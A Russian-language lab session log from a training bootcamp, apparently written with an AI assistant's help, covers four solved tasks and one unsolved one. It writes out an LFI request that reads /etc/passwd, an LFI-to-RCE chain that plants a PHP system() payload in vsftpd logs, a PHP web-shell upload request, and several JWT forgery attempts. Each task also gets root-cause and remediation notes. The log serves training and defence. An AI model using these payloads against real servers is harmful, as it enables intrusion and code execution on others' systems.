# 2026-12-27 — Сессия Bootcamp: 4 задачи за день, порог 300 пройден

> День недели: Вс (27.12.2026), неделя 2 спринта. Сессия: ~05:00–13:00 (по чату).
> Плейсхолдеры флагов: реальные UUID — в `_SPRINT/.ai-out/flags.txt` (gitignored).

## Итог дня

| Задача | Хост | Вектор | Баллы |
|---|---|---|---|
| [web-2-1] LFI | www.edu.stf (.235) | `/api/read.php?file=` без валидации | +50 |
| [web-2-2] RCE | www.edu.stf (.235) | LFI + log poisoning vsftpd | +50 |
| [infra-1] Разведка | (внешние ресурсы) | email из index.php через LFI | +50 |
| [web-4] RCE | shop.edu.stf (.238) | Arbitrary File Upload (EDB-50106) | +50 |

**Итого за сессию: +200 баллов. Накопленный итог спринта: 300 баллов, 6 задач.**
**Рейтинг: ~2400 → 1191.** Порог «закрытые программы» (300) пройден.

## [web-2-1] LFI на www.edu.stf (.235)

### Цель из задания
«Реализуйте LFI на узле www.edu.stf (10.124.1.235). Флаг лежит в файле `/etc/pt.flag`».

### Путь
1. Подсказки платформы (10.127.2.150) указали эндпоинт `/api/read.php?file=...`
   (упомянутый в hint-1 `/api/file.php` — 404, приманка).
2. Baseline: `GET /api/read.php?file=/opt/cpu.txt` → `CPU Usage: 1%` (этот же файл
   легитимно опрашивается `assets/getLoad.js` с интервалом 10 с).
3. `GET /api/read.php?file=/etc/passwd` → полный passwd → валидация отсутствует.
4. `GET /api/read.php?file=/etc/pt.flag` → `<FLAG web-2-1>`.

### Причина (source disclosure через php://filter)
```php
<?php
error_reporting(0);
$file = $_GET['file'];
if (isset($file)) { include("$file"); } else { echo "Invalid params"; }
```
- Файл берётся из GET и сразу идёт в `include()`. Никаких whitelist/realpath/open_basedir.
- `error_reporting(0)` глушит warning'и — «пустой ответ» ≠ «файла нет». Урок из 26.12:
  отрицательный результат — гипотеза, а не факт.

### Remediation
- Не принимать путь от пользователя: белый список ID → путь на сервере.
- Если путь неизбежен: `realpath()` + проверка префикса разрешённой директории,
  `open_basedir`, `allow_url_include=Off` (стоит по умолчанию, проверить),
  флаговые файлы — права 600, владелец не www-data.

## [web-2-2] LFI → RCE через log poisoning (www.edu.stf)

### Цель из задания
«Реализуйте RCE на узле www.edu.stf» (подсказки: FTP-логи, netcat, параметр `ci`).

### Путь
1. `/etc/vsftpd.conf`: `anonymous_enable=NO`, лог `/var/log/vsftpd.log`.
2. Попытка FTP-логина → лог пишет строку `[<USER>] FAIL LOGIN` — **имя пользователя
   попадает в лог без фильтрации**.
3. Отправляю FTP-логин с `USER = <?php system($_GET['ci']); ?>` (python-сокет,
   `.ai-out/ftp-poison.py`) → payload оседает в `/var/log/vsftpd.log`.
4. `GET /api/read.php?file=/var/log/vsftpd.log&ci=/home/rceflag` → `include()`
   исполняет PHP из лога → флаг прямо в HTML-ответе.

### Почему сработало
`include()` (в отличие от `readfile()`) **исполняет** PHP-код в подключаемом файле.
LFI + контролируемая запись в читаемый файл = RCE. Классическая цепочка
LFI → log poisoning.

### Что не сработало (проверено, чтобы не переоткрывать)
- `data://`, `php://input` → 500: `allow_url_include=Off`.
- Логи Apache/auth/syslog — недоступны на чтение www-data.
- `include` лога vsftpd напрямую — работает (не только через filter).

### Remediation
- Не включать пользовательский ввод через `include`.
- Логи: ротация + права (недоступны www-data), экранирование/валидация username
  на стороне FTP-демона, мониторинг аномальных записей в логах (SIEM).

## [infra-1] Внешняя разведка

Задание: «Восстановите пропущенные символы в адресе r***s@edu.stf».
Подсказка: «поищите информацию о сотрудниках на сайте компании (www.edu.stf)».

Электронные почты были прямо в HTML главной страницы `.235` (блок Contact Us):
`r_andrews@edu.stf | t_mathis@edu.stf | s_dotson@edu.stf`.
Ответ: `r_andrews@edu.stf`. Баллы: +50.

### Методический вывод
«Внешняя разведка» на стенде — это **чтение контента**, а не уязвимость.
Урок: сначала прочитай то, что сервис обязан показать (HTML, комментарии, метаданные),
потом ищи дыры. Вписывается в принцип «спрашивать, что сервис расскажет сам» (26.12).

## [web-4] Arbitrary File Upload → RCE на shop.edu.stf (.238)

### Цель из задания
«Получите RCE посредством Arbitrary File Upload. Для получения флага выполните `/home/rceflag`».

### Путь
1. Стартовая страница — «BCORE Admin Dashboard Template | Login Page» (шаблон).
2. Подсказки назвали уязвимые скрипты: `ExAddProduct.php`, `ExChangePicture.php`
   и PoC: exploit-db.com/exploits/50106 (Phone Shop Sales Managements System 1.0).
3. На стенде движок развёрнут **в корне** (не в `/osms/`): `Execute/ExChangePicture.php`
   → 200. Каталог `/osms/` пустой (index of /osms) — приманка.
4. PoC 2: `POST /Execute/ExChangePicture.php`, multipart: `IDUser=6`,
   поле `Image; filename=ptshell.php` c `<?php system($_GET['rev']); ?>` →
   «The profilepicture is successfully Updated».
5. Шелл: `GET /assets/img/Profile_Uploaded/ptshell.php?rev=id`
   → `uid=33(www-data)`.
6. `?rev=/home/rceflag` → `<FLAG web-4>`.

### Причина
`ExChangePicture.php` сохраняет загруженный файл в web-доступный каталог
(`assets/img/Profile_Uploaded/`) без проверки расширения/содержимого и без авторизации.
Apache исполняет `.php` в docroot → произвольное выполнение кода от www-data.

### Remediation
- Авторизация и CSRF на всех Execute/* эндпоинтах.
- Whitelist расширений + MIME-проверка содержимого (re-encode через GD/Imagick).
- Хранить загрузки вне docroot или на отдельном (статическом) домене.
- Запрет исполнения PHP в каталогах загрузок (`php_admin_flag engine off`).
- Рандомизация имён файлов; логирование загрузок.

### Косвенная находка
`POST /Execute/ExAddProduct.php` (PoC 1) отдаёт SQL-ошибку с **именем БД**:
`Incorrect integer value: '' for column 'hellophones'.'product'.'IDUser'`
→ MySQL/MariaDB, схема `hellophones`, таблица `product`. Ошибка в ответе без
обработки = information disclosure (для будущих задач, не сдавалось).

## Тупик дня (зафиксирован, чтобы не повторять)

### [web-5] SQLi на tokenizer.edu.stf (.239) — НЕ РЕШЕНО, гипотезы в заметки
Что сделано (≈1 ч):
- `token.php` — генератор JWT HS256: `{"user":"James","dir":"samples","key":"qwerty",...}`.
  Никакие GET/POST/заголовки не влияют на payload.
- `check.php?jwt=` — единственный потребитель: валидный JWT → листинг каталога из `dir`
  (файлы не из БД, но SQLi по заданию есть где-то в этом движке).
- `samples/` — 23 пустых файла (приманка).
- PostgreSQL 5432: `no pg_hba.conf entry for host 10.127.214.114` → только локальные
  коннекты приложения.
- Фаззинг (свой список 79 имён + dirb common.txt): других эндпоинтов нет.
- JWT-атаки: `alg:none` (все регистры), tamper с оригинальной подписью,
  секрет из payload (`key=qwerty`), секрет=конкатенации полей, homemade-схемы
  (HMAC от praw, h.praw, sha256/md5 ключа) — **все не подошли**.
- Секрет HS256 не угадан точечными проверками; брутфорс — вне правил стенда.

Гипотезы на будущее (если вернёмся):
1. SQLi может быть в параметре, который не виден (cookie? вложенный JWT? header с токеном?).
2. Возможна цепочка через RCE на .235/.238 (та же подсеть, доступ к 5432 .239 изнутри).
3. Секрет JWT может быть стандартным для этого дистрибутива движка —
   скачать исходник с sourcecodester и прочитать конфиг.

## Метрики сессии
- Задач решено: 4 (web-2-1, web-2-2, infra-1, web-4). Тупик: 1 (web-5, ~1 ч).
- Баллы: +200. Всего спринт: 300, 6 задач.
- Рейтинг: 1191 (было ~2400).
- Лимит отчётов: 3/сутки (web-2-1 + web-2-2 + infra-1), web-4 — принят завтра утром.
- Время активной работы: ~4.5 ч.
